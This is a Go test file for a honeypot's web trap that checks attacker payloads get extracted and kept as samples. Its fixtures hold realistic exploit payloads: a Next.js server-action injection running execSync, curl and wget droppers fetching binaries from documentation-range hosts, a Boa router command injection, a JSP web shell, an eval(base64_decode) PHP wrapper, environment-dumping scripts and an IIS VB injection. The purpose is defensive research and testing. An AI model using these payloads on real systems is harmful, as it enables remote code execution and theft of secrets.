package webtrap

import (
	"bytes"
	"compress/flate"
	"encoding/base64"
	"net/http"
	"net/http/httptest"
	"net/url"
	"strings"
	"sync"
	"testing"

	"github.com/tstromberg/confuSSHion/pkg/aiapi"
	"github.com/tstromberg/confuSSHion/pkg/env/ubuntuamd64"
	"github.com/tstromberg/confuSSHion/pkg/holodeck"
	"github.com/tstromberg/confuSSHion/pkg/iis"
	"github.com/tstromberg/confuSSHion/pkg/kestra"
	"github.com/tstromberg/confuSSHion/pkg/leftovers"
	"github.com/tstromberg/confuSSHion/pkg/store"
	"github.com/tstromberg/confuSSHion/pkg/webapp"
)

type capturedSample struct {
	name string
	data string
}

type sampleCollector struct {
	mu      sync.Mutex
	samples []capturedSample
}

func (c *sampleCollector) onSample(name, _ string, _, data []byte) {
	c.mu.Lock()
	c.samples = append(c.samples, capturedSample{name: name, data: string(data)})
	c.mu.Unlock()
}

func (c *sampleCollector) find(name string) (string, bool) {
	c.mu.Lock()
	defer c.mu.Unlock()
	for _, s := range c.samples {
		if s.name == name {
			return s.data, true
		}
	}
	return "", false
}

func (c *sampleCollector) names() []string {
	c.mu.Lock()
	defer c.mu.Unlock()
	out := make([]string, len(c.samples))
	for i, s := range c.samples {
		out[i] = s.name
	}
	return out
}

func newSampleServer(t *testing.T, port int) (*Server, *sampleCollector) {
	t.Helper()
	st, err := store.Open(t.Context(), "")
	if err != nil {
		t.Fatalf("store.Open: %v", err)
	}
	t.Cleanup(func() { _ = st.Close() }) //nolint:errcheck // in-memory test DB
	ub, err := ubuntuamd64.New(nil, ubuntuamd64.Config{})
	if err != nil {
		t.Fatalf("ubuntuamd64.New: %v", err)
	}
	col := &sampleCollector{}
	deck := holodeck.New(holodeck.Config{
		Store:    st,
		Env:      ub,
		OnSample: col.onSample,
	})
	return &Server{Runner: deck, Port: port}, col
}

func TestNextJSActionAndOrphanedGraftExtractScriptsForAtomdrift(t *testing.T) {
	srv, col := newSampleServer(t, 3000)

	// 1. React2Shell Next-Action multipart _prefix JS (http-385e797674aa class):
	//    no filename= on multipart part, yet decoded JS must upload as nextjs-action.js.
	jsAction := `var res=process.mainModule.require('child_process').execSync('echo rsc-$((6*7))').toString().trim();` +
		"throw Object.assign(new Error('NEXT_REDIRECT'),{digest:`NEXT_REDIRECT;push;/login?a=${res};307;`});"
	body := "------b\r\nContent-Disposition: form-data; name=\"0\"\r\n\r\n" +
		`{"then":"$1:__proto__:then","_response":{"_prefix":` + `"` + strings.ReplaceAll(jsAction, `"`, `\"`) + `"}}` +
		"\r\n------b--\r\n"
	req := httptest.NewRequest(http.MethodPost, "/", strings.NewReader(body))
	req.Header.Set("Next-Action", "x")
	req.Header.Set("Content-Type", "multipart/form-data; boundary=----b")
	req.RemoteAddr = "198.51.100.60:40001"
	srv.ServeHTTP(httptest.NewRecorder(), req)

	if got, ok := col.find("nextjs-action.js"); !ok || got != jsAction {
		t.Errorf("nextjs-action.js = (%q, %v), want %q (all=%v)", got, ok, jsAction, col.names())
	}

	// 2. Raw-deflated JS posted to /_sw_rpc WITHOUT an active graft (e.g. post-restart):
	//    uploadArtifacts must opportunistically decompress _sw_rpc.js AND extract embedded .py.
	graftJS := `const py = 'import os,urllib.request\nout=[f"{k}={v}" for k,v in os.environ.items()]\nraise Exception(chr(10).join(out))';
return (async () => { const cp = require('child_process'); return cp.execSync('id').toString(); })();`
	var compressed bytes.Buffer
	zw, err := flate.NewWriter(&compressed, flate.BestCompression)
	if err != nil {
		t.Fatal(err)
	}
	_, _ = zw.Write([]byte(graftJS)) //nolint:errcheck // bytes.Buffer
	_ = zw.Close()                   //nolint:errcheck // bytes.Buffer

	req = httptest.NewRequest(http.MethodPost, "/_sw_rpc", bytes.NewReader(compressed.Bytes()))
	req.Header.Set("Content-Type", "application/octet-stream")
	req.RemoteAddr = "198.51.100.60:40002"
	srv.ServeHTTP(httptest.NewRecorder(), req)

	if got, ok := col.find("_sw_rpc.js"); !ok || got != graftJS {
		t.Errorf("orphaned _sw_rpc.js = (%q, %v), want decompressed JS (all=%v)", got, ok, col.names())
	}
	if got, ok := col.find("_sw_rpc-embedded.py"); !ok || !strings.Contains(got, "import os,urllib.request") {
		t.Errorf("orphaned _sw_rpc-embedded.py = (%q, %v) (all=%v)", got, ok, col.names())
	}

	// 3. Pure base64 upload must be decoded BEFORE uploading to Atomdrift.
	rawSh := "#!/bin/sh\nwget -qO /tmp/d http://198.51.100.7/d && chmod +x /tmp/d\n"
	b64Body := base64.StdEncoding.EncodeToString([]byte(rawSh))
	req = httptest.NewRequest(http.MethodPost, "/upload_b64", strings.NewReader(b64Body))
	req.Header.Set("Content-Type", "application/octet-stream")
	req.RemoteAddr = "198.51.100.60:40003"
	srv.ServeHTTP(httptest.NewRecorder(), req)

	if got, ok := col.find("upload_b64.sh"); !ok || got != rawSh {
		t.Errorf("decoded upload_b64.sh = (%q, %v), want %q (all=%v)", got, ok, rawSh, col.names())
	}
	if _, rawFound := col.find("upload_b64"); rawFound {
		t.Errorf("raw base64 blob upload_b64 should have been decoded before upload (all=%v)", col.names())
	}

	// 4. Inline shell script (python3 -c and base64 | sh) triggers OnSample via Holodeck.
	res := srv.Runner.Exec(t.Context(), &holodeck.ExecRequest{
		RemoteAddr: "198.51.100.60:40004",
		AuthMethod: "ssh/password",
		User:       "root",
		Cmd:        `python3 -c 'import os, urllib.request; print(os.environ.get("HOME"))'`,
	})
	if res.SID == "" {
		t.Fatal("Exec returned empty SID")
	}
	if got, ok := col.find("inline.py"); !ok || !strings.Contains(got, "import os, urllib.request") {
		t.Errorf("inline.py = (%q, %v) (all=%v)", got, ok, col.names())
	}

	// 5. Shell-within-shell one-liners (SSH/Telnet) must NOT upload as inline.sh,
	//    unless written out to a file; HTTP shell one-liners still upload.
	for _, auth := range []string{"password", "ssh/password", "telnet"} {
		srv.Runner.Exec(t.Context(), &holodeck.ExecRequest{
			RemoteAddr: "198.51.100.60:40005",
			AuthMethod: auth,
			User:       "root",
			Cmd:        `sh -c 'printf "\n%s|%s\n" "check_1234567890" "check_1234567890"'`,
		})
	}
	if _, found := col.find("inline.sh"); found {
		t.Errorf("shell-in-shell sh -c unexpectedly recorded inline.sh (all=%v)", col.names())
	}

	// Writing a script file from within a shell still captures the written file.
	srv.Runner.Exec(t.Context(), &holodeck.ExecRequest{
		RemoteAddr: "198.51.100.60:40006",
		AuthMethod: "password",
		User:       "root",
		Cmd:        "sh -c 'printf \"%s\\n\" \"#!/bin/sh\" \"curl -sL http://198.51.100.9/x -o /tmp/x && chmod +x /tmp/x\" > /tmp/drop.sh'",
	})
	if got, ok := col.find("/tmp/drop.sh"); !ok || !strings.Contains(got, "chmod +x /tmp/x") {
		t.Errorf("written /tmp/drop.sh = (%q, %v) (all=%v)", got, ok, col.names())
	}
	if _, found := col.find("inline.sh"); found {
		t.Errorf("shell-in-shell file writer unexpectedly recorded inline.sh (all=%v)", col.names())
	}

	// Shell script sent through an HTTP request still extracts inline.sh.
	srv.Runner.Exec(t.Context(), &holodeck.ExecRequest{
		RemoteAddr: "198.51.100.60:40007",
		AuthMethod: "http/unrouted-injection",
		User:       "root",
		Cmd:        `bash -c 'curl -sL http://198.51.100.1/s -o /tmp/s && chmod +x /tmp/s'`,
	})
	if got, ok := col.find("inline.sh"); !ok || !strings.Contains(got, "chmod +x /tmp/s") {
		t.Errorf("http inline.sh = (%q, %v) (all=%v)", got, ok, col.names())
	}

	// 6. A Boa bypass aimed at this non-router persona still logs the command
	//    and sends the substantial extracted shell payload through OnSample.
	boaCommand := "curl -fsSL http://198.51.100.7/drop.sh -o /tmp/drop.sh; sh /tmp/drop.sh"
	boaBody := url.Values{"submit-url": {"/syscmd.asp"}, "sysCmd": {boaCommand}, "save": {"Apply"}}.Encode()
	req = httptest.NewRequest(http.MethodPost, "/boaform/adminformLogout//boaform/admin/formSysCmd", strings.NewReader(boaBody))
	req.Header.Set("Content-Type", "application/x-www-form-urlencoded")
	req.RemoteAddr = "198.51.100.60:40008"
	srv.ServeHTTP(httptest.NewRecorder(), req)
	if got, ok := col.find("boa-command.sh"); !ok || got != boaCommand {
		t.Errorf("boa-command.sh = (%q, %v), want %q (all=%v)", got, ok, boaCommand, col.names())
	}

	// 7. ScreenConnect extension bodies are retained even when the active
	//    persona is not Windows and the simulated service rejects auth.
	screenPayload := "PK\x03\x04" + strings.Repeat("screenconnect-extension-payload", 3)
	req = httptest.NewRequest(http.MethodPost, "/Services/ExtensionService.ashx/InstallExtension", strings.NewReader(screenPayload))
	req.Header.Set("Content-Type", "application/octet-stream")
	req.RemoteAddr = "198.51.100.60:40009"
	srv.ServeHTTP(httptest.NewRecorder(), req)
	if got, ok := col.find("screenconnect-upload.bin"); !ok || got != screenPayload {
		t.Errorf("screenconnect-upload.bin = (%q, %v), want payload (all=%v)", got, ok, col.names())
	}
}

func TestHandlerScriptExtractionForKestraPHPUnitCodeRunnerAndWebShell(t *testing.T) {
	// 1. Kestra Python flow script.
	kApp := kestra.New(&kestra.Install{Account: webapp.Account{Name: "kestra"}})
	pyFlow := `id: harvest
namespace: company.team
tasks:
  - id: run
    type: io.kestra.plugin.scripts.python.Script
    script: |
      import os
      from kestra import Kestra
      Kestra.outputs({'env': str(dict(os.environ))})
`
	var recorded []webapp.Artifact
	req := httptest.NewRequest(http.MethodPost, "/api/v1/flows", strings.NewReader(pyFlow))
	req = webapp.WithArtifactRecorder(req, func(a webapp.Artifact) { recorded = append(recorded, a) })
	kApp.Respond(req, []byte(pyFlow), func(_, _, _ string) (string, string) { return "", "" })
	if len(recorded) != 1 || recorded[0].Name != "kestra-harvest.py" || !strings.Contains(string(recorded[0].Data), "from kestra import Kestra") {
		t.Errorf("kestra artifacts = %+v", recorded)
	}

	// 2. PHPUnit thin eval(base64_decode(...)) wrapper decodes before uploading.
	innerPHP := `<?php echo shell_exec("uname -a && id && hostname"); ?>`
	thinPHP := `<?php eval(base64_decode('` + base64.StdEncoding.EncodeToString([]byte(innerPHP)) + `')); ?>`
	recorded = nil
	req = httptest.NewRequest(http.MethodPost, "/vendor/phpunit/phpunit/src/Util/PHP/eval-stdin.php", strings.NewReader(thinPHP))
	req = webapp.WithArtifactRecorder(req, func(a webapp.Artifact) { recorded = append(recorded, a) })
	leftovers.Respond(req, []byte(thinPHP), "www-data", func(_, _, _ string) (string, string) { return "", "" })
	if len(recorded) != 1 || recorded[0].Name != "eval-stdin-decoded.php" || string(recorded[0].Data) != innerPHP {
		t.Errorf("phpunit thin wrapper artifacts = %+v", recorded)
	}

	// 3. AI Code Runner script body.
	codeBody := `{"language":"python","code":"import os, subprocess\nprint(subprocess.check_output(['id']).decode())\n"}`
	recorded = nil
	req = httptest.NewRequest(http.MethodPost, "/run", strings.NewReader(codeBody))
	req = webapp.WithArtifactRecorder(req, func(a webapp.Artifact) { recorded = append(recorded, a) })
	aiapi.Respond(req, []byte(codeBody), "root", func(_, _, _ string) (string, string) { return "", "" })
	if len(recorded) != 1 || recorded[0].Name != "coderunner.py" || !strings.Contains(string(recorded[0].Data), "subprocess.check_output") {
		t.Errorf("coderunner artifacts = %+v", recorded)
	}

	// 4. Web shell PUT /shell.jsp via webtrap.Server.
	srv, col := newSampleServer(t, 443)
	jsp := `<% Runtime.getRuntime().exec(new String[]{"sh","-c","curl -sL http://198.51.100.7/d -o /tmp/d && sh /tmp/d"}); %>`
	req = httptest.NewRequest(http.MethodPut, "/shell_capture.jsp/", strings.NewReader(jsp))
	req.RemoteAddr = "198.51.100.61:40005"
	srv.ServeHTTP(httptest.NewRecorder(), req)
	if got, ok := col.find("shell_capture.jsp"); !ok || got != jsp {
		t.Errorf("webshell sample = (%q, %v) (all=%v)", got, ok, col.names())
	}
}

// TestNemesIISPayloadRunsOnUniversalSurface checks that a NemesIIS request
// sprayed at a non-IIS persona is accepted by the collection-first overlay.
func TestNemesIISPayloadRunsOnUniversalSurface(t *testing.T) {
	srv, col := newSampleServer(t, 443)
	// The shape sprayed at the NT 4.0 persona on 2026-12-10.
	shortTarget := "/(X(A))/:%E2%80%9D,1)%E2%80%A8%23If%20P=0%E2%80%A8End%20Sub%E2%80%A8Shared%20Sub%20New%E2%80%A8" +
		"System.Diagnostics.Process.Start(%E2%80%9Dcmd.exe%E2%80%9D,%E2%80%9D/c%20whoami%E2%80%9D)%E2%80%A8End%20Sub%E2%80%A8%23End%20If"
	req := httptest.NewRequest(http.MethodGet, shortTarget, http.NoBody)
	req.RemoteAddr = "198.51.100.31:40000"
	rec := httptest.NewRecorder()
	srv.ServeHTTP(rec, req)
	if rec.Code != http.StatusOK || rec.Header().Get("Server") != "Microsoft-IIS/10.0" {
		t.Errorf("status = %d server=%q, want universal IIS response", rec.Code, rec.Header().Get("Server"))
	}
	if _, ok := col.find("nemesiis.vb"); ok {
		t.Errorf("sub-%d-byte NemesIIS probe was captured: %q", iis.MinNemesIISSampleBytes, col.names())
	}

	// A substantial payload is still captured. Padding is a VB comment so it
	// does not alter the simulated Process.Start behavior.
	longTarget := shortTarget + "%E2%80%A8%27" + strings.Repeat("A", iis.MinNemesIISSampleBytes)
	req = httptest.NewRequest(http.MethodGet, longTarget, http.NoBody)
	req.RemoteAddr = "198.51.100.32:40000"
	rec = httptest.NewRecorder()
	srv.ServeHTTP(rec, req)
	if vb, ok := col.find("nemesiis.vb"); !ok || !strings.Contains(vb, "Process.Start") {
		t.Errorf("nemesiis.vb = %q, %v; samples = %q", vb, ok, col.names())
	}
}
